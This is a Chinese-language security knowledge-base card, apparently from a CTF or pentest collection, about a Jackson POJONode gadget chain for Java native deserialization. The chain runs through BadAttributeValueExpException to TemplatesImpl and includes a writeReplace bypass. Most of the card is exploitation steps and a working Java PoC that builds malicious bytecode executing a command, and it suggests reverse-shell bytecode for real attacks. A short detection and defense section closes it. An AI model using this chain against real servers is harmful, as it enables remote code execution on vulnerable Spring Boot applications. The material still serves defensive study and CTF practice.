---
id: web-java-deser-jackson-pojonode-bava-writereplace-templatesimpl
title: Jackson POJONode#toString 触发 getter 原理与 BAVA 入口链：处理 BaseJsonNode.writeReplace 后打 TemplatesImpl
type: scenario
domain: web
path: web/java/deserialization/jackson
technique: jackson-pojonode-bava-getter-templatesimpl
aliases:
- bypassit1
- POJONode toString getter
- Jackson POJONode 链
- BadAttributeValueExpException POJONode
- BaseJsonNode writeReplace
- Jackson 原生反序列化 getter
tags:
- java
- deserialization
- jackson
- pojonode
- badattributevalueexp
- templatesimpl
- getter
- writereplace
- ctf
cve: []
severity: critical
confidence: high
status: verified
created: '2026-11-14'
updated: '2026-11-14'
verification:
  verified_by: verifier-V723
  verified_at: '2026-11-14T03:34:49+08:00'
  notes: 已对照原文与 16 图核对：图02 JDK8 运行演示 getter 调用；图03-06 serializeValue→BeanSerializer.serialize→serializeFields→serializeAsField(_accessorMethod.invoke)；图07 /bypassit 无过滤 readObject；图08/09 Spring Boot 2.6.11 + jackson-databind 2.13.3；图10 writeReplace 抛 IllegalArgumentException(Failed to JDK serialize POJONode... NPE)；图11 writeObject0 检查逻辑；图12 注释 BaseJsonNode.writeReplace；图13-16 POJONode 未重写 toString→InternalNodeMapper.nodeToString→STD_WRITER.writeValueAsString 及 18 个子类。BAVA 入口为原文文字给出，最终 calc 执行未见截图、原文仅称 POC 打通(PoC 为本地序列化/反序列化)。dedup top 为 JDK17 EventListenerList/AOP 卡(likely_duplicate)，已核定入口、JDK 环境与构造均不同，非同一链，force 新增理由成立，卡内已补 JDK15+ BAVA 失效的边界。未设 affected_versions
---

## 一句话结论

Jackson 的 `POJONode` 没有重写 `toString`，继承 `BaseJsonNode.toString` → `InternalNodeMapper.nodeToString` → `ObjectWriter.writeValueAsString`，后者按 JavaBean 约定用 `BeanPropertyWriter.serializeAsField` 反射调用目标对象的全部 getter；把填好 `_bytecodes` 的 `TemplatesImpl` 放进 `POJONode`、再通过反射塞进 `BadAttributeValueExpException` 的 `val` 字段，反序列化 BAVA 时 `readObject` 调 `val.toString()` 即触发 `TemplatesImpl.getOutputProperties` 加载恶意字节码；序列化前需删除/绕过 `BaseJsonNode.writeReplace`（其 `NodeSerialization.from(this)` 抛 NPE 导致 `ObjectOutputStream.writeObject0` 的 invokeWriteReplace 失败）。

## 原理

- **Jackson 序列化即调用 getter**：`ObjectMapper.writeValueAsString` → `DefaultSerializerProvider.serializeValue`（`findTypedValueSerializer` 得到 `BeanSerializer`）→ `BeanSerializer.serialize`（写 `{`/`serializeFields`/`}`）→ `BeanSerializerBase.serializeFields` 遍历 `BeanPropertyWriter` → `BeanPropertyWriter.serializeAsField` 中 `final Object value = (_accessorMethod == null) ? _field.get(bean) : _accessorMethod.invoke(bean, ...)`——对每个属性执行 getter 反射调用。
- **POJONode 是 toString 的桥**：`POJONode` 继承 `BaseJsonNode`，本身不实现 `toString`；`BaseJsonNode.toString()` 返回 `InternalNodeMapper.nodeToString(this)`，后者 `STD_WRITER.writeValueAsString(n)`。于是对 POJONode 调 toString 等价于「用 Jackson 序列化其内部对象」，内部对象的 getter 全部被调用。
- **为什么选 POJONode**：`BaseJsonNode` 的 18 个子类中（ArrayNode/BigIntegerNode/BinaryNode/BooleanNode/ContainerNode/DecimalNode/DoubleNode/FloatNode/IntNode/LongNode/MissingNode/NullNode/NumericNode/ObjectNode/POJONode/ShortNode 等）几乎都只装对应 JSON 类型；只有 `POJONode` 能包裹任意 Java Object，且不重写 toString，因此成为 getter 触发的通用载体。
- **BAVA 入口**：`BadAttributeValueExpException` 可序列化，其 `readObject` 会执行 `valObj.toString()`（JDK 8 等版本无额外校验）；反射把 `val` 字段改为装载 TemplatesImpl 的 POJONode 后，反序列化即进入上述 toString→getter 链，最终 `TemplatesImpl.getOutputProperties()` → `newTransformer()` → `defineClass` 执行 `_bytecodes` 中 AbstractTranslet 子类的构造/静态代码。
- **writeReplace 坑**：`ObjectOutputStream.writeObject0` 会检查 `ObjectStreamClass.hasWriteReplaceMethod()`，有则调用 `invokeWriteReplace`。`BaseJsonNode` 恰好实现 `Object writeReplace() { return NodeSerialization.from(this); }`，而 `NodeSerialization.from` 在处理含 TemplatesImpl 的 POJONode 时抛 NullPointerException，包装成 `IllegalArgumentException: Failed to JDK serialize 'POJONode' value: (was java.lang.NullPointerException)`，序列化在本地就失败。
- **绕过 writeReplace**：删除/注释依赖中 `BaseJsonNode.writeReplace`（改 jackson-databind 源码重编译，或用字节码工具移除该方法）后，`hasWriteReplaceMethod()` 为 false，序列化顺利生成；实战也可改用不经过该检查的 payload 构造框架/其他 toString 入口。

## 触发条件

- 目标对不可信数据执行 Java 原生反序列化（如 `new ObjectInputStream(request.getInputStream()).readObject()`），且无 ObjectInputFilter/黑名单。
- classpath 含 jackson-databind（Spring Boot 的 spring-boot-starter-web 默认带入；原文环境 Spring Boot 2.6.11 + jackson 2.13.3）。
- JDK 可达 `com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl`（JDK 8 默认）。
- 构造端能处理/绕过 `BaseJsonNode.writeReplace`（改包或换构造方式）。

## 利用步骤

1. 用 javassist/CtClass 生成继承 `AbstractTranslet` 的恶意类，构造器写入 `Runtime.getRuntime().exec("calc")`，取 `toBytecode()`。
2. 反射构造 `TemplatesImpl`：`_bytecodes=[恶意字节码]`、`_name="xx"`、`_tfactory=new TransformerFactoryImpl()`。
3. `POJONode node = new POJONode(templates)`；`BadAttributeValueExpException val = new BadAttributeValueExpException(null)`，反射设置 `val.val = node`。
4. 处理 `BaseJsonNode.writeReplace`：修改 jackson-databind 中该方法（删除/注释）并重新打包依赖，使 `ObjectOutputStream` 不再调用 writeReplace。
5. `oos.writeObject(val)` 生成序列化字节；对目标 `/bypassit` 等 readObject 入口发送该字节，反序列化触发 calc/命令。
6. 实战可改为回连 shell 的 AbstractTranslet 字节码，或结合其他入口（EventListenerList、JSONArray toString 等）。

## PoC

```java
CtClass clazz = pool.makeClass("a");
clazz.setSuperclass(pool.get(AbstractTranslet.class.getName()));
CtConstructor ctor = new CtConstructor(new CtClass[]{}, clazz);
ctor.setBody("java.lang.Runtime.getRuntime().exec(\"calc\");");
clazz.addConstructor(ctor);
byte[][] bytes = new byte[][]{ clazz.toBytecode() };

TemplatesImpl templates = TemplatesImpl.class.newInstance();
setValue(templates, "_bytecodes", bytes);
setValue(templates, "_name", "xx");
setValue(templates, "_tfactory", new TransformerFactoryImpl());

POJONode node = new POJONode(templates);
BadAttributeValueExpException val = new BadAttributeValueExpException(null);
Field f = val.getClass().getDeclaredField("val");
f.setAccessible(true);
f.set(val, node);

// 需先移除 BaseJsonNode.writeReplace（否则 writeObject 抛
// IllegalArgumentException: Failed to JDK serialize `POJONode` value ... NPE）
ByteArrayOutputStream bos = new ByteArrayOutputStream();
new ObjectOutputStream(bos).writeObject(val);
```

## 变体与关联

- 与库内 `jackson-native-deserialization-getter-tostring-templates-rce` 的关系：同一 Jackson POJONode→getter→TemplatesImpl sink，该卡以 EventListenerList/ysomap 为入口并概述 writeReplace 绕过；本卡补齐 BAVA 入口的具体构造、writeReplace 的 NPE 细节与删除方法步骤，以及 getter 调用链源码定位，属同 sink 不同入口/PoC 的补充。
- 与 JDK17 卡 `web-java-deserialization-jackson-pojonode-spring-aop-templatesimpl-jdk17` 的边界：本卡入口依赖 JDK8（JDK15 之前）的 `BadAttributeValueExpException.readObject` 调用 `val.toString()`；JDK15 起 `val` 字段类型变为 String，BAVA 入口失效，需改用 `EventListenerList → UndoManager → Vector.toString` 等入口，并常配合 Spring AOP 代理解决 TemplatesImpl 模块访问与 getter 稳定性问题。
- 与 fastjson 的对应链（`web-java-deser-fastjson-badattribute-jsonarray-templatesimpl-native-chain`）思路一致：BAVA#readObject → toString → Jackson/fastjson 的 getter 遍历。
- Jackson 反射获取 getter 的顺序官方不保证，链有时不稳定；可用 Spring AOP 的 JdkDynamicAopProxy 代理目标接口收窄 getter 集合（见既有 Jackson 卡的稳定化建议）。
- `BaseJsonNode` 其他可装载对象的子类不存在，寻找替代载体时可从「调用 writeValueAsString 且可序列化」的类入手。

## 检测与防御

- 禁止对不可信数据使用 Java 原生反序列化；必须使用时配置 `ObjectInputFilter` 白名单，覆盖 `BadAttributeValueExpException`、`com.fasterxml.jackson.databind.node.POJONode`、`TemplatesImpl` 等 gadget 类。
- 对反序列化后的 `TemplatesImpl.newTransformer`/`defineClass` 调用、POJONode toString 触发的 ObjectMapper 序列化做 RASP 监控。
- 业务避免把不可信对象放进 JsonNode/POJONode 并触发 toString；升级 JDK 并开启默认反序列化过滤（8u121+/17xx 配置）。
- 流量侧检测 `AC ED 00 05`/`rO0AB` 原生序列化特征；关注含 `com.fasterxml.jackson.databind.node.POJONode`、`BadAttributeValueExpException` 的异常反序列化请求。
